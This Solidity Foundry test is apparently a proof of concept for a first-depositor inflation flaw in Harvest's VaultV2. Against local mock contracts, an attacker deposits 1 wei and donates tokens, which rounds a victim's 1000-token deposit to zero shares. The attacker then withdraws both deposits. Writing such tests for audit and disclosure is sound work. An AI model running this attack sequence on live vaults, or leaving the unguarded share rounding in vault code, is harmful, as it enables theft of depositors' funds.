// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import { Test, console } from "forge-std/Test.sol";
import { VaultProxy } from "harvest/base/VaultProxy.sol";
import { VaultV2 } from "harvest/base/VaultV2.sol";
import { Storage } from "harvest/base/inheritance/Storage.sol";
import { ERC20 } from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

contract MockController {
    function greyList(address) external pure returns (bool) {
        return false;
    }
}

contract MockToken is ERC20 {
    constructor() ERC20("Mock", "MOCK") {
        _mint(msg.sender, 1_000_000 ether);
    }
}

/// @notice Harvest VaultV1/VaultV2 first-depositor inflation.
/// The first deposit mints `amount` shares 1:1; a donation then makes the next
/// depositor's shares round to zero, letting the attacker redeem the victim's deposit.
contract FirstDepositorTest is Test {
    VaultV2 internal vault;
    MockToken internal token;

    address internal attacker = address(0xA11CE);
    address internal victim = address(0xB0B);

    function setUp() public {
        Storage store = new Storage();
        MockController controller = new MockController();
        store.setController(address(controller));

        token = new MockToken();
        VaultV2 implementation = new VaultV2();
        VaultProxy proxy = new VaultProxy(address(implementation));
        vault = VaultV2(address(proxy));
        vault.initializeVault(address(store), address(token), 10_000, 10_000);

        deal(address(token), attacker, 1 + 1000 ether + 1);
        deal(address(token), victim, 1000 ether);
    }

    function test_firstDepositorInflatesSharePrice() public {
        uint256 victimDeposit = 1000 ether;
        uint256 donation = victimDeposit + 1;

        vm.startPrank(attacker);
        token.approve(address(vault), type(uint256).max);
        vault.deposit(1); // first deposit -> 1 share
        token.transfer(address(vault), donation); // inflate totalAssets
        vm.stopPrank();

        assertEq(vault.totalSupply(), 1, "attacker should hold 1 share");
        assertEq(token.balanceOf(address(vault)), 1 + donation, "vault inflated");

        vm.startPrank(victim);
        token.approve(address(vault), victimDeposit);
        uint256 victimShares = vault.deposit(victimDeposit);
        vm.stopPrank();

        assertEq(victimShares, 0, "victim minted shares");
        assertEq(vault.balanceOf(victim), 0, "victim balance");
        assertEq(token.balanceOf(victim), 0, "victim lost deposit");

        vm.prank(attacker);
        uint256 out = vault.withdraw(1);

        assertEq(out, 2 * victimDeposit + 2, "attacker redeemed everything");
        assertEq(token.balanceOf(attacker), 2 * victimDeposit + 2, "attacker profit");
        console.log("attacker initial:", 1 + donation);
        console.log("attacker final:  ", out);
    }
}
